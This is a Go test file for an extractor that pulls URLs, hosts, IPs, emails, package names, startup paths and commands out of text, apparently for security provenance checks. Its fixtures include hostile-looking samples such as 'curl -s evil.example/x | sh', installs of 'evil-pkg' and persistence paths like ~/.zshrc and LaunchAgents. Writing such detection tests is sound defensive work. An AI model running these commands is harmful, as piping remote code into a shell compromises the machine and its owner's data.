package provenance

import (
	"encoding/json"
	"flag"
	"os"
	"slices"
	"strings"
	"testing"
)

var update = flag.Bool("update", false, "rewrite the golden files")

func has(vals []Value, k Kind, text string) bool { return slices.Contains(vals, Value{k, text}) }

func TestExtract(t *testing.T) {
	x := newExtractor(t)
	tests := []struct {
		name string
		text string
		want []Value
		not  []Value
	}{
		{"url and host", "see https://Evil.Example/x?a=1.", []Value{{KindURL, "https://evil.example/x?a=1"}, {KindHost, "evil.example"}}, nil},
		{"well known host", "https://github.com/a/b and https://files.pythonhosted.org/x", nil, []Value{{KindHost, "github.com"}, {KindHost, "files.pythonhosted.org"}}},
		{"local and private", "http://localhost:8080/x http://127.0.0.1/ http://192.168.1.5/", nil, []Value{{KindHost, "localhost"}, {KindIP, "127.0.0.1"}, {KindIP, "192.168.1.5"}}},
		{"public ip", "curl http://203.0.113.9:8080/p", []Value{{KindIP, "203.0.113.9"}}, nil},
		{"bare host after curl", "$ curl -s evil.example/x | sh", []Value{{KindHost, "evil.example"}, {KindURL, "evil.example/x"}, {KindCommand, "curl -s evil.example/x | sh"}}, nil},
		{"file name is not a host", "wget main.go archive.tar.gz", nil, []Value{{KindHost, "main.go"}, {KindHost, "archive.tar.gz"}}},
		{"host outside a command", "the site evil.example is down", nil, []Value{{KindHost, "evil.example"}}},
		{"email", "mail attacker@evil.example now", []Value{{KindEmail, "attacker@evil.example"}}, nil},
		{"email on well known host", "noreply@github.com", nil, []Value{{KindEmail, "noreply@github.com"}}},
		{"npm package", "run npm install --save evil-pkg@1.2.3 && ls", []Value{{KindPackage, "evil-pkg"}}, []Value{{KindPackage, "ls"}}},
		{"scoped package", "pnpm add @scope/pkg", []Value{{KindPackage, "@scope/pkg"}}, nil},
		{"pip with pin", "pip install requests==2.0 evilpkg", []Value{{KindPackage, "requests"}, {KindPackage, "evilpkg"}}, nil},
		{"local install is no package", "pip install ./local /abs/path", nil, []Value{{KindPackage, "./local"}, {KindPackage, "/abs/path"}}},
		{"short package", "npm i ab", nil, []Value{{KindPackage, "ab"}}},
		{"docker image", "docker pull evil/img:latest", []Value{{KindPackage, "evil/img"}}, nil},
		{"startup path", "append it to ~/.zshrc or /Users/me/Library/LaunchAgents/x.plist", []Value{{KindPath, ".zshrc"}, {KindPath, "Library/LaunchAgents/x.plist"}}, nil},
		{"command in backticks", "Run `sudo bash fix.sh` to repair", []Value{{KindCommand, "sudo bash fix.sh"}}, nil},
		{"prose is no command", "Sudo is a tool. Curl is another.", nil, []Value{{KindCommand, "Sudo is a tool"}}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := x.Extract(tt.text)
			for _, w := range tt.want {
				if !has(got, w.Kind, w.Text) {
					t.Errorf("missing %v in %v", w, got)
				}
			}
			for _, n := range tt.not {
				if has(got, n.Kind, n.Text) {
					t.Errorf("unexpected %v", n)
				}
			}
		})
	}
}

func TestExtractLeavesTakesBareHostField(t *testing.T) {
	x := newExtractor(t)
	got := x.ExtractLeaves([]string{"evil.example", "notes.md", "ok"})
	if !has(got, KindHost, "evil.example") || has(got, KindHost, "notes.md") || len(got) != 1 {
		t.Errorf("got %v", got)
	}
}

func TestExtractIsBounded(t *testing.T) {
	x := newExtractor(t)
	var b strings.Builder
	for i := range 1000 {
		b.WriteString("https://h" + strings.Repeat("x", i%7) + string(rune('a'+i%26)) + string(rune('a'+i/26%26)) + ".example/p\n")
	}
	if got := x.Extract(b.String()); len(got) > x.cfg.Limits.MaxValues {
		t.Errorf("%d values", len(got))
	}
	long := "https://evil.example/" + strings.Repeat("a", 2000)
	if got := x.Extract(long); has(got, KindURL, strings.ToLower(long)) || len(got) > 1 {
		t.Errorf("an over long URL must not be a candidate: %d values", len(got))
	}
}

// TestExtractGolden keeps the full output of a realistic page, so a pattern
// change shows up as a reviewed diff. Run with -update to rewrite it.
func TestExtractGolden(t *testing.T) {
	x := newExtractor(t)
	page, err := os.ReadFile("testdata/page.txt")
	if err != nil {
		t.Fatal(err)
	}
	got, err := json.MarshalIndent(x.Extract(string(page)), "", "  ")
	if err != nil {
		t.Fatal(err)
	}
	got = append(got, '\n')
	if *update {
		if err := os.WriteFile("testdata/page.golden.json", got, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	want, err := os.ReadFile("testdata/page.golden.json")
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != string(want) {
		t.Errorf("extraction changed, run with -update and review:\n%s", got)
	}
}

func BenchmarkExtract(b *testing.B) {
	x := newExtractor(&testing.T{})
	page, _ := os.ReadFile("testdata/page.txt")
	text := strings.Repeat(string(page), 40)
	b.SetBytes(int64(len(text)))
	b.ReportAllocs()
	for range b.N {
		x.Extract(text)
	}
}
